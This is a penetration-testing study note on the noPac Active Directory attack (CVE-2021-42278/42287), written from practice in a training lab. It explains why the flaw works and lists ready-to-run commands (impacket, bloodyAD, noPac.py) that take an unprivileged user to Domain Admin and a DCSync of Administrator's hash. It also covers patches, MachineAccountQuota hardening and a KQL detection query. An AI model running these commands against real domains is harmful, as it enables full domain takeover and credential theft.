---
titulo: "noPac (CVE-2021-42278 and CVE-2021-42287): from domain user to Domain Admin"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Privilege escalation
fecha: 2026-12-02
actualizado: 2026-12-03
resumen: "How an unprivileged user becomes Domain Admin with noPac (CVE-2021-42278 and CVE-2021-42287): why it works, manual exploitation, detection and defense."
tags: [Active Directory, Kerberos, Privilege escalation, DCSync]
---

**noPac**, also known as **sAMAccountName spoofing**, is the combination of two **Active Directory** vulnerabilities: **CVE-2021-42278** and **CVE-2021-42287**. It affects domain controllers (AD DS) running any version of **Windows Server** without **Microsoft**'s November 2021 security updates.

With it, any domain user, with no privileges at all, gets a service ticket for the domain controller on behalf of any user, **Administrator** included. In other words, the whole domain.

## The two vulnerabilities

- **CVE-2021-42278**: Active Directory did not check that a computer account's `sAMAccountName` ended in `$`, so a computer account could be given the DC's name without the `$`.
- **CVE-2021-42287**: when the KDC can't find the account named in a TGT, it retries the lookup with a `$` appended. And since the TGT didn't record who had requested it, nothing stopped that account from being a different one.

Together, they make the KDC mistake a computer account we created for the DC itself.

## How it works

The precondition is having a domain account and being able to write the **sAMAccountName** attribute of a computer account. The easiest way is the *MAQ* (**MachineAccountQuota**), a legitimate feature that sets how many computer accounts an unprivileged user can join to the domain, with a password of their own choosing. The default is 10, set by the domain's **ms-DS-MachineAccountQuota** attribute.

Once the computer account exists, its *SPNs* (**Service Principal Names**) have to be cleared: otherwise, when it's renamed, the DC tries to update the SPNs to the new name (`HOST/DC01`…), which already belong to the real DC, and the change fails. Then we write the DC's name into the **sAMAccountName**, without the dollar sign (`$`) that marks computer accounts. With that name (DC01, for example) and the password we gave the account, we request a TGT from the KDC and get a TGT for the client DC01 (no dollar). So far this is all expected, legitimate behavior: an account called DC01, without a dollar, poses no risk.

However, once the account gets its original name back, there's no account called DC01 left in the domain. That's when the S4U2Self comes in: with the TGT obtained earlier, we request a service ticket "to ourselves", but on behalf of a privileged user such as Administrator. This is where the two identities in the ticket come into play: the target service is set by the TGT (which says DC01), while the impersonated user is the one we choose (Administrator). Since DC01 no longer exists, the KDC retries the lookup with a `$`, resolves DC01$ and assumes the S4U2Self comes from the DC itself. The result is a ticket for Administrator, with their PAC (Domain Admins), encrypted with the DC01$ account key, which is why the DC's services accept it.

The KDC doesn't spot the trick because, before the patch, the TGT didn't include the original requester's SID: nothing checked that the account behind the TGT was still the same one after the rename. The patch adds that information to the PAC (PAC_REQUESTOR) and validates it when issuing the service ticket.

## Prerequisite check

First, confirm that the DC is vulnerable and that the user can create computer accounts:

```bash
nxc smb 10.10.10.10 -u user -p 'password' -M nopac
nxc ldap 10.10.10.10 -u user -p 'password' -M maq
```

## Manual exploitation

The commands use generic names: the domain is `domain.local`, the DC is `DC01` (`10.10.10.10`) and `user` is the unprivileged account. The screenshots come from the lab where I practiced it, where the DC is called `ACADEMY-EA-DC01`; the password and hashes are redacted.

1. Create the computer account (the MAQ)

```bash
impacket-addcomputer 'domain.local/user:password' -method SAMR -computer-name 'ATTACK01$' -computer-pass 'Str0ngPass!' -dc-ip 10.10.10.10
```

![Creating the ATTACK01$ computer account](../images/noPac1.png)

We confirm that the ATTACK01$ computer account was created

![Checking that the computer account was created](../images/noPac2.png)

2. Clear the SPNs

```bash
bloodyAD --host 10.10.10.10 -d domain.local -u user -p 'password' set object 'ATTACK01$' servicePrincipalName
```

![Clearing the SPNs](../images/noPac3.png)

3. Rename ATTACK01$ to the DC's name, without the `$`

It has to be exactly the DC's `sAMAccountName` without the `$`: `DC01` in the example, `ACADEMY-EA-DC01` in the screenshot.

```bash
bloodyAD --host 10.10.10.10 -d domain.local -u user -p 'password' set object 'ATTACK01$' sAMAccountName -v 'DC01'
```

![Renaming the computer account to the DC's name](../images/noPac8.png)

4. Request a TGT with the computer account, now called DC01

```bash
impacket-getTGT 'domain.local/DC01:Str0ngPass!' -dc-ip 10.10.10.10
```

The TGT is saved to `DC01.ccache`.

5. Give the computer account its name back, ATTACK01$

```bash
bloodyAD --host 10.10.10.10 -d domain.local -u user -p 'password' set object 'DC01' sAMAccountName -v 'ATTACK01$'
```

6. Run the S4U2Self: request a "self-ticket" on behalf of Administrator

With `-altservice` we change the ticket's service to `cifs/DC01.domain.local`: since it's encrypted with the DC01$ key, it's valid for any service on the DC.

```bash
export KRB5CCNAME=DC01.ccache
impacket-getST -self -impersonate Administrator -altservice cifs/DC01.domain.local -k -no-pass -dc-ip 10.10.10.10 'domain.local/DC01'
```

![Requesting the self-ticket as Administrator and getting a service ticket for the DC](../images/noPac9.png)

7. Check that the ticket works with a DCSync that returns Administrator's hash

```bash
# getST prints the exact .ccache name when it saves it
export KRB5CCNAME=Administrator@cifs_DC01.domain.local@DOMAIN.LOCAL.ccache
impacket-secretsdump -k -no-pass -just-dc-user 'DOMAIN/Administrator' DC01.domain.local
```

![Verifying the noPac exploitation with a DCSync](../images/noPac10.png)

## Common errors

- **`KRB_AP_ERR_SKEW(Clock skew too great)`**: your clock and the DC's differ by more than 5 minutes, and Kerberos won't accept it. Sync it with `sudo ntpdate 10.10.10.10`.
- **`Name or service not known`** when using `-k`: with Kerberos you have to target the DC by name, so `DC01.domain.local` has to resolve. Add it to `/etc/hosts` if needed.
- **The S4U2Self can't find the account**: the name in step 3 isn't exactly the DC's `sAMAccountName` without the `$`, so the KDC looks for `NAME$` and finds nothing. It happened to me in the lab: I renamed the account to `DC01` when the DC was called `ACADEMY-EA-DC01`.
- **`KDC_ERR_TGT_REVOKED(TGT has been revoked)`**: the DC is patched ([KB5008380](https://support.microsoft.com/help/5008380)). The KDC checks that the account that requested the TGT is still the same one and rejects the ticket.
- **`ERROR_DS_NAME_ERROR_NOT_UNIQUE: Name translation: Input name mapped to more than one output name`** in secretsdump: there's more than one account with that name (in another domain of the forest, for example). Prefix it with the NetBIOS domain name, `DOMAIN/Administrator`, as in the screenshot.

## Cleanup

When you're done, delete the computer account. The user who created it usually can't, but Administrator's hash can:

```bash
impacket-addcomputer 'domain.local/Administrator' -hashes ':<NT hash>' -computer-name 'ATTACK01$' -delete -dc-ip 10.10.10.10
```

## The automated way

[noPac](https://github.com/Ridter/noPac) runs the whole process in one go:

```bash
python3 noPac.py 'domain.local/user:password' -dc-ip 10.10.10.10 -dc-host DC01 -shell --impersonate administrator -use-ldap
```

## Defense and detection

- **Patches**: [KB5008102](https://support.microsoft.com/help/5008102) (CVE-2021-42278) and [KB5008380](https://support.microsoft.com/help/5008380) (CVE-2021-42287), from November 2021.
- **Set MachineAccountQuota to 0**, and let only accounts with that delegated permission join computers to the domain.
- **Events to watch on the DC**: 4741 (a computer account is created), 4742 (a computer account is changed) and 4781 (an account is renamed), especially when the new name matches a DC's without the `$`.

A computer account being renamed to a name without the `$` has no legitimate explanation: it's exactly step 3. In Microsoft Sentinel, for example:

```kql
SecurityEvent
| where EventID == 4781
| where OldTargetUserName endswith "$" and not(NewTargetUserName endswith "$")
| project TimeGenerated, Computer, SubjectAccount, OldTargetUserName, NewTargetUserName
```

In any other SIEM the condition is the same: a 4781 event where the old name ends in `$` and the new one doesn't.

## References

- Microsoft Security Response Center: [CVE-2021-42278](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-42278) and [CVE-2021-42287](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-42287) advisories.
- Microsoft: [KB5008102: Active Directory Security Accounts Manager hardening changes (CVE-2021-42278)](https://support.microsoft.com/help/5008102).
- Microsoft: [KB5008380: Authentication updates (CVE-2021-42287)](https://support.microsoft.com/help/5008380).
- Charlie Clark (exploitph): [CVE-2021-42287/CVE-2021-42278 Weaponisation](https://exploit.ph/cve-2021-42287-cve-2021-42278-weaponisation.html), where he explains how to exploit both together. The vulnerabilities were discovered by Andrew Bartlett of Catalyst IT.
- The Hacker Recipes: [sAMAccountName spoofing](https://www.thehacker.recipes/ad/movement/kerberos/principal-confusion/samaccountname-spoofing).
- [Ridter/noPac](https://github.com/Ridter/noPac): the tool used in the automated way.
- HTB Academy: [Active Directory Enumeration & Attacks](https://academy.hackthebox.com/course/preview/active-directory-enumeration--attacks) module, where I practiced it.
